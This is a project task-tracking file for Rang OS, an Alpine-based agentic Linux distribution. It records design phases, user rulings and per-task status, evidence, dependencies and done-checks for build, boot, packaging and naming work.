> **PHASE 0 re-design (rulings 1.24-1.29) consolidated, reviewed (R16-R19, all B, fixed:
> `plan/design/14-review.md`) and approved 2026-12-24 (ruling 1.30). Execution resumed: T03.12, T11.12, T09.2 done; plan change P1 applied; T04.12, T02.15 done; T10.13, T10.14 done (CI green, reports on https://gdassori.github.io/rangos/); T11.1 done (pull request 1); T04.13 done (pull request 4); next T05.2, then T06.1. From ruling 1.34 on, the whole campaign runs in cloud sessions, VM tests in CI (`test/ci.list`); how it is run: `plan/README.md`.** Earlier approval: ruling 1.23. Index: `plan/design/00-index.md`; roadmap:
> `plan/design/12-roadmap.md`; open questions: `plan/design/13-questions.md`; conflicts:
> `plan/design/00-conflicts.md`.

# Rang OS - tasks

Status: `[ ]` todo · `[~]` in progress · `[x]` done (with evidence) · `[!]` blocked.
Naming: the product is Rang OS (codename Betta); in code the name comes from `recipe.conf`.
CLIs: `rang` (system), `ao` (packages), `vw` (views), `smith` (light agent). Task ids below are the
area ids (T02.3 = task 3 of `plan/design/02-boot-image.md`); the area file holds the detail, this
file the summary, Depends, Done-check and Out of scope. `python3 plan/check-plan.py` validates them.
Heartbeat: every step updates this file and is committed and pushed. Public repository since 2026-12-24: https://github.com/gdassori/rangos (history squashed into one root commit at publication; the earlier local history is kept in the local branch `archive/pre-public`, never pushed). Push with HTTPS: this host rewrites https to ssh and its ssh config is broken: `U=https://github.com/gdassori/rangos.git; GIT_CONFIG_GLOBAL=/dev/null git -c credential.helper='!gh auth git-credential' push "$U" main`.
Repository for every task: `~/src/personal/oldname`, base `main`, one branch per task
`task/N.M-<slug>`.

## Phase 0 - complete design (plan/design/)

- [x] 0.1 W1: areas 2, 4, 9. Done 2026-12-24: 02-boot-image (189 lines), 04-storage (252),
  09-security (196). Spikes: systemd-boot boot counting fell back to the old slot after 2
  tries in OVMF; BootNext one-shot works; sbsign/sbverify OK and byte-identical; lts
  modules 80 MB squashfs-xz; cryptsetup +6.7 MB in initrd.
- [x] 0.2 W2: areas 3, 8. Done 2026-12-24: 03-base-system (376 lines), 08-session-ui (233);
  spike: NM+iwd+eudev Ethernet DHCP PASS in QEMU (boot 3.1 s, initrd 16.9 MB); Wi-Fi
  hwsim association not achieved (T03.1); desktop +75 MB xz -> must live in the sidecar.
- [x] 0.3 W3: areas 5, 6. Done 2026-12-24: 05-software (507 lines), 06-agent (622). Spikes:
  Claude Code 2.1.352 runs on alpine:3.25 from Anthropic's apk repo (296 MiB binary);
  llama-server serves Anthropic /v1/messages and Claude Code runs against it without
  login, but its default request is ~12k tokens; F8: apk add/fix/upgrade OK after the
  D: edit, kernel upgrade unproven (stub package proposed); Chromium headless SIGTRAP.
- [x] 0.4 W4: areas 1, 7, 10, 11. Done 2026-12-24: 01-product (206 lines), 07-views (318), 10-quality (217), 11-distribution (284); 10 open questions; grammar change {x!}/root pending orchestrator (0.5).
- [x] 0.8 W5: product name. Done 2026-12-24: 01a-name.md (101 lines), 10 candidates x 5
  checks; top 3 pagurus, ecdys, paguro; DNS-only domain checks, no USPTO/EUIPO search.
- [x] 0.5 Consolidation. Done 2026-12-24: cross-area decisions X1-X17 applied to the area files;
  new files `plan/design/00-conflicts.md` (22 conflicts and gaps, not decided), `13-questions.md`
  (24 open questions), `12-roadmap.md` (milestones M0-M6 and a v1.1 backlog); this file regenerated
  (111 area tasks, each with Depends, Done-check, Out of scope); `plan/proposal.md` rewritten;
  `plan/design.md` marked as history; `plan/check-plan.py` checks ids, fields and acyclicity.
  Second pass (orchestrator-verified): C1-C22 ruled (X18), 19 applied, C4/C7/C18 -> user questions
  QC4/QC7/QC18 (27 open); new T03.10 dispatcher skeleton; 43 Out-of-scope lines made concrete;
  `check-plan.py` RESULT OK on 112 tasks, 0 placeholder markers, lockfile only `recipe.lock`.
- [x] 0.6 Independent review of the whole design (fresh reader): gaps, contradictions,
  unbacked claims; findings triaged A/B. Done-check: review committed, every B closed. Done
  2026-12-24: `14-review.md` (R1-R15); orchestrator ruling applied to the area files, this file
  and `12-roadmap.md` (00-cross-area X19); 13 B findings closed, R9/R15 (A) are QV9/QV15.
- [x] 0.7 Publish the design as a readable page; user rules on the open questions. Published at hive-site /sites/rangos-design/; ruling 1.23: all 29 questions decided 2026-12-24 as the orchestrator recommended.
- [x] 0.9 Re-design for the classic Alpine install (rulings 1.24-1.29). Done 2026-12-24: X21 (ad75a83), areas re-designed (fdc7fe8, c48a1d1), consolidation (9ab3cd1), review R16-R19 fixed (7026aa7), approved by ruling 1.30 together with Q11.4 (no cache) and QX1 (automatic local hint).

## Phase 1 - user decisions

- [x] 1.1 Base distribution. Ruling: left to Claude -> D1 (Alpine in a single UKI,
  root in RAM, self-rebuilding). Evidence: design.md "User rulings".
- [x] 1.2 First target. Ruling: VM/ISO live. Evidence: design.md.
- [x] 1.3 Meaning of agentic. Ruling: agent as shell, Claude Code + local fallback.
- [x] 1.4 Interface. Ruling: TTY + tmux only.
- [ ] 1.5 Superseded by 1.15 (the OS will be distributed).
- [x] 1.6 Agent credentials. Ruling 2026-12-22: Claude Code with the user's personal
  subscription login, credentials in `~/.claude` on `/data`, no API key (design.md).
- [x] 1.7 Offline model: optional download sized to RAM (questionnaire 2026-12-23). Was: Recommended: `Qwen3-Coder-30B-A3B-Instruct-UD-Q4_K_XL.gguf`
  (already on the host) copied to the VM's `/data/models`; VM sized at 24 GB RAM
  for that test only. Alternative: a small 3-4B model to download (lighter, weaker).
- [x] 1.8 Host test tools. Plan change 2026-12-22: no host install needed; QEMU + OVMF
  run in an `alpine:3.25` container with `--device /dev/kvm` (the host user has an ACL on
  /dev/kvm). Evidence: `docker run --rm --device /dev/kvm alpine:3.25 sh -c 'test -r
  /dev/kvm -a -w /dev/kvm && echo kvm-rw-ok'` -> kvm-rw-ok.
- [x] 1.9 Graphics: sway + foot + grim (questionnaire). Was: Recommended: sway + foot + grim/slurp + greetd/
  tuigreet (Wayland). Alternatives: i3 + maim + lightdm (X11); fluxbox (X11, not tiling).
- [x] 1.10 Browser: Chromium native only (questionnaire). Was: Headless Chromium for the agent in phase 3, Google Chrome via box/Flatpak in
  phase 7? Recommended: yes.
- [x] 1.11 .deb support. Ruling 2026-12-22: Alpine core + disposable boxes (D6).
- [x] 1.13 Viste (D7, phase 8). Ruling 2026-12-22: "procedi con questo progetto" [go ahead with this project].
- [x] 1.14 License: Apache-2.0 (questionnaire). Was: Recommended: Apache-2.0 for our code; Alpine packages keep theirs;
  tldr-derived data CC BY 4.0 with attribution.
- [x] 1.15 Hosting: GitHub org (questionnaire). Was: host, owner and when it goes public. Recommended: GitHub
  under a project org named after the product, public at v0.1; every push on your yes.
- [x] 1.16 English only, distributed product, not called the old codename (design.md).
- [x] 1.17 Product name: RangOS (ruling 2026-12-24). Recipe switch = one line, applied
  when execution resumes (R.1 made it a one-line change). Candidates checked 2026-12-22: "Zoo" weak (collides with
  zoo.dev, which ships an agent called Zookeeper; Apache ZooKeeper; ZooLinux; poor
  searchability). Recommended: run the 5 checks (software trademark/GitHub, search with
  linux/os, command name free in Alpine/Debian/npm/crates, domain, pronounceable) on
  the user's shortlist; Claude's candidate: Pagurus.
- [x] 1.12 mise support. Ruling 2026-12-22: "vorrei supportare mise" [I'd like to support mise] -> 6.3.
- [x] 1.18 Networking: Wi-Fi + Ethernet from the live image, full iproute2 (design.md).
- [x] 1.19 Codename Betta (`VERSION_CODENAME=betta`, recipe `PRODUCT_CODENAME`); theme for later lines is QN1.
- [x] 1.20 Package manager is `ao`, not `rang` (ruling 2026-12-24; X16). `rang` stays the system command.
- [x] 1.21 A second, very light agent besides Claude Code (ruling 2026-12-24; X17).
- [x] 1.22 The light agent is our own and is named `smith` (ruling 2026-12-24).
- [x] 1.23 All 29 open questions of `plan/design/13-questions.md` decided as recommended (ruling
  2026-12-24: the user answered "ok"). Consequences in `plan/design/00-cross-area.md` X20.

## Done (evidence kept from the first execution phase)

- [x] 2.1 Recipe and rootfs builder. Evidence 2026-12-22: merged 786d74f; orchestrator
  re-ran from clean `out/`: exit=0, `rootfs.cpio.zst` 3.7 MB (13 MB unpacked, 22 pkgs,
  Alpine v3.25), cpio lists etc/os-release, init, sbin/init; NAME="the old codename"; `iso` rc=2.
  Depends: -. Done-check: `./build.sh rootfs` exits 0 in `alpine` Docker;
  `out/rootfs.cpio.zst` exists; `du -h` recorded in design.md D1;
  `zstd -dc out/rootfs.cpio.zst | cpio -t | grep -x etc/os-release`.
  Out of scope: kernel, UKI, boot.
- [x] 2.2 UKI packing. Evidence 2026-12-22: merged 39b5e6b; orchestrator re-ran from
  clean `out/`: exit=0, `oldname.efi` 47 MB (kernel 7.3.10-0-virt), 4 sections
  .linux/.initrd/.cmdline/.osrel, cmdline matches, 28 virtio modules in cpio,
  NAME/PRETTY_NAME ok, no HOME_URL, `iso` rc=2. F1-F2 closed.
  Depends: 2.1. Done-check: `./build.sh efi` exits 0; `out/oldname.efi` exists;
  `objdump -h out/oldname.efi | grep -E '\.linux|\.initrd|\.cmdline'` shows 3 sections;
  size recorded in D1. Out of scope: ISO, test harness.
- [x] 2.3 QEMU harness and first boot. Evidence 2026-12-22: merged de9172c; orchestrator
  re-ran from clean `out/`: build=0, `test/boot.sh` x3 -> OLDNAME-READY after 2.0s,
  NAME="the old codename", oldname-ready in default runlevel, `run.sh false` rc=1, kernel
  7.3.10-0-virt, 123 MB used of 2 GB, no leftover container.
  Depends: 2.2, 1.8. Done-check: `test/boot.sh out/oldname.efi` exits 0 (marker
  `OLDNAME-READY` on serial within 60 s); `test/run.sh 'cat /etc/os-release'` prints
  `NAME="the old codename"`; boot time recorded in design.md. Out of scope: agent, /data.
- [x] 2.5 Size diet (F3). Evidence 2026-12-22: merged 32055bd; orchestrator re-ran from
  clean `out/`: all=0; efi 20,637,696 B (was 47 MB; target <20 MB missed by ~0.6 MB),
  iso 25.5 MB; boot efi 1.6s, iso 1.4s; MODS-OK (ext4 vfat overlay tun); mkinitfs not
  installed; `apk audit` 0 errors; 119 modules kept of 889. Original text:: keep only the modules the target needs (list in oldname.conf),
  store them uncompressed, drop mkinitfs and its deps. Depends: 2.3. Done-check:
  `du -h out/oldname.efi` < 47 MB (target < 20 MB, record in D1); `test/boot.sh` passes;
  `test/run.sh 'lsmod | grep -c virtio'` > 0. Out of scope: hardware variant (5.2).
- [x] 2.4 Hybrid ISO. Evidence 2026-12-22: merged 4310ea3; orchestrator re-ran
  `rm -rf out && ./build.sh all` exit=0; `oldname.iso` 51 MB, El Torito UEFI entry;
  boot as CD-ROM 1.5s, as USB disk (`ISO_AS_DISK=1`) 1.7s, `.efi` 1.9s. Real USB and
  hardware not verified (task 5.2).
  Depends: 2.3. Done-check: `./build.sh iso` exits 0; `test/boot.sh out/oldname.iso`
  exits 0. Out of scope: real hardware.
- [x] 8.1 Language spec + parser + `view check`. Evidence 2026-12-22: merged de5ce40;
  orchestrator re-ran `./build.sh views` build=0, cargo test 8+3 passed (injection test
  included), static-pie binary 396 KiB; 5 valid examples rc=0, 5 broken rc=1 with
  `file:line:col` errors; an extra malformed view caught (unknown field + destructive
  warning). Tokens (cl100k): Wi-Fi view 63 vs 451 for minimal HTML+JS (7.2x, not the
  25-50x estimated); grammar card 339 tokens.
- [x] R.1 Product name out of the code. Evidence 2026-12-22: merged e4e36a8; orchestrator
  re-ran: `git grep -niE '<old-codename>|<user>' -- . ':!plan'` -> only recipe.conf PRODUCT_NAME/ID;
  `./build.sh all` exit=0; efi OS-READY 2.1s, iso 1.5s; os-release/hostname from recipe;
  `./vm` reached OS-READY. Worker's rename test (Testos) passed. Original text: name, ID, binary prefix and default user come
  from the recipe; remove every hard-coded `oldname`/`the old codename` and `<user>`; rename the
  `view` binary if it collides (busybox/vim `view`). Depends: -. Done-check:
  `git grep -niE '<old-codename>|<user>'` lists only plan/ history and the recipe value;
  build + `test/boot.sh` pass; changing the name in the recipe changes os-release.

## M1 - v0.1: core-vm with the agent shell

### T01.1 `LICENSE`, `NOTICE`, `THIRD_PARTY.md`, SPDX header check [M1]
`LICENSE`, `NOTICE`, `THIRD_PARTY.md`, SPDX header check. Detail and decisions: `plan/design/01-product.md`.
- Status: [~] finished on branch task/T01.1 2026-12-25 (CI run 51776125493 green), pull request held: its last commit stamps the SPDX line on 69 existing files and would conflict with every open branch, and once the check is in CI a new file without the line fails. To do before the pull request: merge the open task branches, rebase, redo the header commit with `scripts/spdx-check --fix`, fix `installer help` (it now prints the SPDX line: skip two lines, not one). Worker's result: `NOTICE` (holder "The Rang OS authors", tldr-pages CC BY 4.0), `THIRD_PARTY.md` generated by `scripts/third-party` from `recipe.lock` and the Alpine index (46 image packages, no external Rust crates), `scripts/spdx-check` with reasoned exemptions, `scripts/test-spdx-check` (22 checks) in test/ci.list; Done-check commands ran: exit 0 on the tree, exit 1 on a planted file. Questions for the owner: the crate manifests and the stub package declare `license = "MIT"` while LICENSE and D01.7 say Apache-2.0; the holder wording and year. Open: no task owns D01.7's in-image licence directory, the licence-field build gate or `sources.txt`.
- Depends: none
- Done-check: `scripts/spdx-check` exits 0 on the tree and exit 1 on a planted file without header; `NOTICE` mentions tldr-pages CC BY 4.0.
- Out of scope: trademark filing.

### T01.2 `TRADEMARK.md` and brand-use policy [M1]
`TRADEMARK.md` and brand-use policy. Detail and decisions: `plan/design/01-product.md`.
- Status: [ ]
- Depends: none
- Done-check: file exists, README links it, no product claim before the checks of 01a pass.
- Out of scope: legal registration.

### T01.6 Apply the product name in `recipe.conf` (X1): `PRODUCT_NAME="Rang OS"`, `PRODUCT_ID=rangos`, `PRODUCT_CODENAME=betta`, CLIs `rang`, `ao`, `vw`; render `VERSION_CODENAME` in os-release [M1]
Apply the product name in `recipe.conf` (X1): `PRODUCT_NAME="Rang OS"`, `PRODUCT_ID=rangos`, `PRODUCT_CODENAME=betta`, CLIs `rang`, `ao`, `vw`; render `VERSION_CODENAME` in os-release. Detail and decisions: `plan/design/01-product.md`.
- Status: [x] Done 2026-12-24, merge of 82d8699. Orchestrator re-ran from a clean `out/`: build all=0, `out/rangos.efi` + `out/rangos.iso`; os-release NAME="Rang OS", PRETTY_NAME="Rang OS 0.1 (Betta)", ID=rangos, VERSION_CODENAME=betta, hostname rangos; ISO as USB disk OS-READY 1.7 s (worker: efi 1.8 s, CD 1.6 s); `git grep -niE '<old-codename>|<user>' -- . ':!plan'` 0 hits. Test image now `rangos-qemu` (same image id; old tag kept until T05.4 merges).
- Depends: none
- Done-check: `./build.sh all` exits 0; `test/run.sh 'grep -E "^(NAME|ID|VERSION_CODENAME)=" /etc/os-release'` prints `NAME="Rang OS"`, `ID=rangos`, `VERSION_CODENAME=betta`; the old codename returns no hit outside `plan/` (`git grep -ni` for it).
- Out of scope: logo, domain, trademark filing.

### T03.10 `rang` and `ao` dispatcher skeleton [M1]
`rang` and `ao` dispatcher skeleton (subcommand table, `--json`, `--help` <= 25 lines, man pages, exit codes). Detail and decisions: `plan/design/03-base-system.md` (D03.14, 00-conflicts C14).
- Status: [x] Done 2026-12-24, merge of da1a66a. Orchestrator re-ran: build all=0; in the VM `rang --help` 23 lines, `ao --help` 10; `rang nosuchcmd` rc=2 with a one-line error; `rang status --json` and `ao search --json` print `{}`; `ao --bogus` rc=2; `ao htop` routes to the add stub (owned by T05.2), rc=0; binaries 356,680 B each, static musl, no external crates; worker: 10 unit tests, man pages render (mandoc), OS-READY 1.8 s. Note: `ao <word>` is the package shorthand (X16), so only bad flags exit 2 for `ao`; `rang status` and `rang doctor` are owned by T03.10 until a task claims them.
- Depends: T01.6
- Done-check: `rang --help` and `ao --help` each print at most 25 lines and exit 0; `rang nosuchcmd` exits 2 with a one-line error naming the unknown subcommand, and `ao --nosuchflag` exits 2 (a bare `ao <word>` is the package shorthand of X16); every subcommand in the dispatch table runs as a stub that exits 0 and prints `{}` for `--json` when its owning task has not landed yet; `man -l docs/man/rang.1` and `man -l docs/man/ao.1` render; exit codes 0/1/2/3 are documented and match D03.14.
- Out of scope: the logic of any individual verb (owned by the tasks that add them: T05.2 and the other verb tasks); a GUI.
- Re-design note (X21.9, 2026-12-24): kept, unaffected. The dispatcher skeleton is still the entry point for every `rang`/`ao` verb, old and new (T02.14-16, T04.12-14, T08.10, T09.12-13, T10.11-12, T11.17-18 all route through it).

### T02.1 `recipe.conf` validator and `./build.sh check`, `recipe.lock` generation [M1]
`recipe.conf` validator and `./build.sh check`, `recipe.lock` generation. Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [x] Done 2026-12-24, merge 0fa2843 (commit 0826e34). Orchestrator re-ran: `./build.sh check` rc=0 `check: ok`; a user.conf with `FOO=1` -> `unknown key FOO in <file>:1`, rc=2; `recipe.lock` 29 packages, `name version sha256`, header branch/mirror/arch, no timestamp (worker: two runs byte-identical, `build.sh all` 0, OS-READY 1.8 s). Not done here: the build does not yet install from the lock (D02.6 local repo + hash check) -> follow-up in T02.2.
- Depends: none
- Done-check: `./build.sh check` exits 0 on the repo recipe; with an unknown key in either `recipe.conf` or `user.conf` it exits 2 naming the key and the file; `./build.sh lock` run twice gives byte-identical files.
- Out of scope: signing; the `user.conf` writer (`ao`/`ao rm`, T05.2).

### T02.12 Add `nls_ascii` to `recipe/modules.list` (X15, F10) [M1]
Add `nls_ascii` to `recipe/modules.list` (X15, F10). Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [x] Done 2026-12-24, merge 60a93e9 (commits 90a7154, aa40ee7). Orchestrator re-ran on a clean build with a 16 MiB FAT image via the new `EXTRA_DISK` option (guest /dev/vda): without the line `mount: mounting /dev/vda on /mnt/e failed: Invalid argument`, nls_ascii not loaded; with it `MOUNT-OK`, nls_ascii loaded; `test/boot.sh` OS-READY after 1.9 s.
- Depends: none
- Done-check: `grep -c '^nls_ascii' recipe/modules.list` prints 1 (with a reason comment); after `./build.sh all`, `test/run.sh 'mkdir -p /mnt/e && mount -t vfat -o ro /dev/vda1 /mnt/e && echo MOUNT-OK'` on a VM with a FAT disk prints `MOUNT-OK` without `iocharset`.
- Out of scope: the full early module set (T02.4).

### T04.10 `/data` on core-vm (from old plan 4.1): a second disk labelled by the recipe, ext4, mounted at boot, `/home/<user>` and the recipe repository on it; no disk means an ephemeral boot [M1]
`/data` on core-vm (from old plan 4.1): a second disk labelled by the recipe, ext4, mounted at boot, `/home/<user>` and the recipe repository on it; no disk means an ephemeral boot. Detail and decisions: `plan/design/04-storage.md`.
- Status: [x] Done 2026-12-24, merge 4b15713 (commit 6240e98). Orchestrator re-ran on the merged tree: build all=0; `test/mkdisk.sh` ext4 image labelled `rangos-data`; boot 1 wrote `~/p` (HOME=/home/user), boot 2 printed `persisted-42` with /data mounted and `/data/recipe` present; no disk -> `EPHEMERAL`, OS-READY 1.7 s. Worker: a wrong-label disk stays unmounted. Gaps carried: `/data/home/<user>` is root-owned until the account task (T08.8); persistence in the harness relies on `sync` (qemu.py kills the VM, no clean poweroff).
- Depends: none
- Done-check: `test/run.sh 'echo x > ~/p'`, reboot with the same disk, `test/run.sh 'cat ~/p'` prints `x`; without the disk the boot still reaches `OS-READY`.
- Out of scope: LUKS (T04.2, T04.3), the full tree of D04.7.
- Re-design note (X21.9, 2026-12-24): unaffected. This is the live/test image's own persistence (its second disk, used by the test harness), unrelated to the installed system's real LUKS root (T04.12). Kept exactly as written.

### T03.12 core-vm network: udhcpc on eth0 and a user-mode NIC in the test harness (F14, QC4 b) [M1]
core-vm network: udhcpc on eth0 and a user-mode NIC in the test harness. Detail and decisions: `plan/design/03-base-system.md` (D03.2, X20 QC4 b).
- Status: [x] Done 2026-12-24, commit 8c964d9 (on main by fast-forward, see F18). Orchestrator re-ran on the merged tree: build all=0; `NET=1 test/run.sh` -> `inet 10.0.2.15/24 scope global eth0` + `NET-OK` (https to the Alpine CDN); without NET the guest has only `lo` and boots normally; `NET=1 test/vm start` + `run` -> NET-OK-VM with the address, `stop` clean. Wall time of a DIRECT=1 run: 1.7 s without NET, 5.2 s with NET (DHCP blocks the boot runlevel, F17). Packages +ifupdown-ng +ca-certificates-bundle; `networking` in the boot runlevel.
- Depends: T10.2
- Done-check: `NET=1 test/run.sh 'ip -4 addr show eth0; wget -qO- https://dl-cdn.alpinelinux.org/alpine/ >/dev/null && echo NET-OK'` prints an address and `NET-OK`; without `NET=1` the guest has no NIC and still reaches `OS-READY`; `NET=1 test/vm start` gives the persistent VM the same network. (Narrowed 2026-12-24 after ruling 1.30: the T05.9 in-VM checks moved to T05.9's own re-done Done-check, `ao --sandbox`, which needs a code change first.)
- Out of scope: NetworkManager and iwd (T03.9), Wi-Fi (T03.1).

### T03.11 Collision check of the `rang` command (01a-name.md) [M1]
Collision check of the `rang` command (01a-name.md, mirrors T05.10/T06.12). Detail and decisions: `plan/design/03-base-system.md`.
- Status: [x] Done 2026-12-25, pull request 3 (squash). Recorded in `plan/design/01a-name.md`. `apk search -e cmd:rang` in alpine:3.25 (28650 packages indexed, control `cmd:curl` prints curl) prints nothing; the trixie `Contents-amd64.gz` (main) has no `bin/rang` path (control `bin/ls`: 3 lines); the known match is the header-only package `librang-dev` (7 paths: `usr/include/rang.hpp`, cmake, pkg-config and doc files), no `/usr/bin/rang`. The orchestrator re-ran the index lookups independently from the APKINDEX files of main and community and the Contents index: 0 matches, controls match. Not checked: the contrib and non-free components, edge/testing beyond an informational run (nothing found).
- Depends: none
- Done-check: `apk search -e cmd:rang` in alpine:3.25 prints nothing (true on 2026-12-24); `zgrep -E '(^|/)s?bin/rang[[:space:]]' Contents-amd64.gz` for Debian trixie prints nothing, or the match (Debian's `rang` terminal-colour library, flagged in 01a-name.md) is checked for a shipped `/usr/bin/rang` and the result recorded in 01a-name.md with its resolution.
- Out of scope: trademark.

### T05.10 Collision check of the `ao` command (X16) [M1]
Collision check of the `ao` command (X16). Detail and decisions: `plan/design/05-software.md`.
- Status: [x] Done 2026-12-25, pull request 3 (squash). Recorded in `plan/design/01a-name.md`. `apk search -e cmd:ao` in alpine:3.25 prints nothing (control `cmd:curl` prints curl); the trixie `Contents-amd64.gz` (main) has no `bin/ao` path (control `bin/ls`: 3 lines). The orchestrator re-ran the index lookups independently from the APKINDEX files of main and community and the Contents index: 0 matches, controls match. Not checked: the contrib and non-free components, edge/testing beyond an informational run (nothing found).
- Depends: none
- Done-check: `apk search -e cmd:ao` in alpine:3.25 prints nothing (true on 2026-12-24); `zgrep -E '(^|/)s?bin/ao[[:space:]]' Contents-amd64.gz` for Debian trixie prints nothing, or the match is recorded in 01a-name.md with the resolution.
- Out of scope: trademark.

### T05.2 `ao`, `ao try`, `ao rm` + user layer + replay [M2]
`ao`, `ao try`, `ao rm` + user layer + replay. Detail and decisions: `plan/design/05-software.md`.
- Status: [x] Done 2026-12-25, pull request 16 squash-merged as ebaf335 at the reviewed head f2f4b0e (review by the other agent: no remaining blocker, after one round of three findings). Evidence: VM run 51800320611 green, `ci-list: 10 of 10`, test/ao.sh 48 ok, log read by the orchestrator: Done-check 1 to 9 each `ok` on an installed disk (`ao htop` with commit `add: htop`, status clean, survives a reboot with no replay step, `ao try jq` leaves no commit and is collected, `ao rm htop` commits `rm: htop`, `ao chromium` direct and `chromium --version` prints, offline one line and exit 1); two requests at once give two correct commits; cleanup with an unreadable record removes nothing; a session's end removes only its own tries. Not verified: the 120 s lock give-up in a VM; the watcher at a physical console logout. Not claimed (F55): rollback of a request killed mid-transaction. Decisions inside the change, for the owner: doas in the installed base set with one rule for ao's root half (stand-in for `rang priv`, T06.2); DHCP on the installed disk; root locked (F39). On main: run 51805695864 (ebaf335) green, `ci-list: 10 of 10`, ao.sh 48 ok, desktop smoke PASS, report published (gh-pages 17315f9), log read by the orchestrator.
- Depends: T04.13, T03.10
- Note: Plan change P1 (2026-12-24): the Done-check needs an installed disk (the live root is in RAM), so this task follows T04.13; T02.1 and T04.10 were dependencies and are done.
- Done-check: in QEMU on an installed disk image: `ao htop` -> `apk info -e htop` succeeds and `git -C /etc log --oneline -- apk/world | head -1` shows `add: htop`; `git -C /etc status` is clean afterwards; reboot; `htop --version` still works with no replay step; `ao try jq` leaves no `/etc` commit, and after a simulated logout (`rc-service os-try-gc start` or the session's own hook) `apk info -e jq` fails; `ao rm htop` commits and `htop` is gone; `ao chromium` installs the package directly with no sysroot bootstrap step and `chromium --version` prints.
- Out of scope: the optional `--sandbox` route (D05.2, T05.9), the agent paths.

### T05.4 Fix F8 with the stub provider (decided, X14; first build task after approval) [M1]
Fix F8 with the stub provider (decided, X14; first build task after approval). Detail and decisions: `plan/design/05-software.md`.
- Status: [x] Done 2026-12-24, merge af7d5a9 (commit 4e1ef01). Orchestrator re-ran on the merged tree (with T01.6 and T03.10) from a clean `out/`: build all=0; `apk --root out/rootfs info -e mkinitfs` rc=1, `rangos-initramfs-stub` installed; no `D:` hand edit left in build.sh; OS-READY 2.1 s; in the VM `apk info -e mkinitfs` rc=1, `rang`/`ao` present; UKI 20,806,656 B. Worker: kernel upgrade proof linux-virt 6.18.71-r0 (v3.24 archive) -> 7.3.11-r0 with the stub, mkinitfs never installed, `apk audit` only config diffs (closes R05.5). Stub signed with a per-build abuild key under out/ (never committed).
- Depends: none
- Done-check: build with the stub; `apk info -e mkinitfs` fails; in a throwaway root with an older `linux-virt` installed from the Alpine archive, `apk upgrade` to the current one does **not** install mkinitfs and `apk audit` is clean; `./build.sh` output UKI boots to the marker.
- Out of scope: the other build.sh changes.
- Re-design note (X21.9, 2026-12-24): stays live-image-only. `rangos-initramfs-stub` must never be installed on the installed system, which needs a real, working `mkinitfs` triggered by every kernel upgrade (02 D02.9/D02.10); the installer (11) installs plain `mkinitfs`, not the stub.

### T05.9 Optional `--sandbox` bwrap route [M1]
Optional `--sandbox` bwrap route (rewritten for ruling 1.24/X21.6/X21.9: repurposed from "Apps sysroot bootstrap and `direct` launch mode without Chromium", which existed to let Claude Code, T06.1, install without waiting for sway; that dependency no longer exists since Claude Code is now a plain `core` install, D05.1/D05.2). Detail and decisions: `plan/design/05-software.md`.
- Status: [~] Merged e15e703 (commit 3b2107c); in-VM done-check pending T03.12 (F14: the VM has no network). Orchestrator re-ran: build all=0; cli tests 23 pass; in the VM `ao --app jq` without /data -> one-line error, rc=1; `bwrap` and `/usr/bin/os-app` present. Worker (in an alpine container, not QEMU): bootstrap + jq, sysroot 6 MiB, second run no reinstall, `os-app jq --version` jq-1.8.2 via bwrap; direct export shares PID 1 mount ns; bubblewrap +19 KiB in the UKI.
- Depends: none (bwrap is a core package; was T04.10, dropped by the re-design)
- Done-check: in QEMU, `ao --sandbox jq` bootstraps `~/.local/share/PRODUCT_ID/sandboxes/jq` (`apk --root ... info -e jq` succeeds) and runs it through `bwrap`; `du -sm` of the bootstrap recorded.
- Out of scope: Chromium and GPU inside the sandbox (that case is optional and unverified, R05.2), the launcher UI (8), any default app routing (nothing defaults to `--sandbox`, D05.1).
- Re-design note (X21.9, 2026-12-24): repurposed, not retired. The old apps-sysroot/agent-pack design is gone (X21.6); this task's merged code becomes the optional `bwrap` sandbox route for untrusted apps (`ao --sandbox <pkg>`), which the Done evidence above (bootstrap + jq via bwrap) already demonstrates. The old Done-check (`/data/apps/sysroot`, `os-app`) is superseded by the one above; the original in-VM gap (F14, no network) is unaffected by this re-design.

### T06.12 Collision check of the `smith` name (ruling 1.22) [M1]
Collision check of the `smith` name (ruling 1.22). Detail and decisions: `plan/design/06-agent.md`.
- Status: [x] Done 2026-12-25, pull request 3 (squash). Recorded in `plan/design/01a-name.md`. `apk search -e cmd:smith` in alpine:3.25 prints nothing (control `cmd:curl` prints curl); the trixie `Contents-amd64.gz` (main) has no `bin/smith` path (control `bin/ls`: 3 lines); crates.io answers 404 for `rangos-smith` (control `serde`: 200). The orchestrator re-ran the index lookups independently from the APKINDEX files of main and community and the Contents index: 0 matches, controls match. Not checked: the contrib and non-free components, edge/testing beyond an informational run (nothing found).
- Depends: none
- Done-check: `apk search -e cmd:smith` in alpine:3.25 prints nothing (true on 2026-12-24); `zgrep -E '(^|/)s?bin/smith[[:space:]]' Contents-amd64.gz` for Debian trixie (and so the Debian box) prints nothing, or the match is recorded with its resolution; the crate name `rangos-smith` is free on crates.io (HTTP 404 on its API page).
- Out of scope: trademark.

### T07.1 Split the crate into `view-core` / `vw` and rename the binary [M1]
Split the crate into `view-core` / `vw` and rename the binary. Detail and decisions: `plan/design/07-views.md`.
- Status: [x] Done 2026-12-24, merge 7e1a860 (commit 16e2229). Orchestrator re-ran: `./build.sh views` 0; tests 8 + 3 pass (11, as before); `out/bin/vw check views/examples/*.view` rc=0, broken examples rc=1; `git grep bin/view` in build.sh/test empty; `vw` 405,840 B; full `build.sh all` on the merged tree 0 and boots. `vw` is not yet installed in the image (a later views task adds it). Closes F7.
- Depends: none
- Done-check: `./build.sh views` exit 0, `cargo test` all pass, `out/bin/vw check views/examples/*.view` exit 0, `git grep -n 'bin/view'` empty in build.sh and tests.
- Out of scope: renderers. Note: `build.sh views` failed here on a stale Alpine image (rust `librustc_driver` symbol errors) and passed after `apk upgrade`; fix by adding `apk upgrade` or a pinned toolchain (spike 3).

### T05.5 Commands generator and `cmd check` [M1]
Commands generator and `cmd check`. Detail and decisions: `plan/design/05-software.md`.
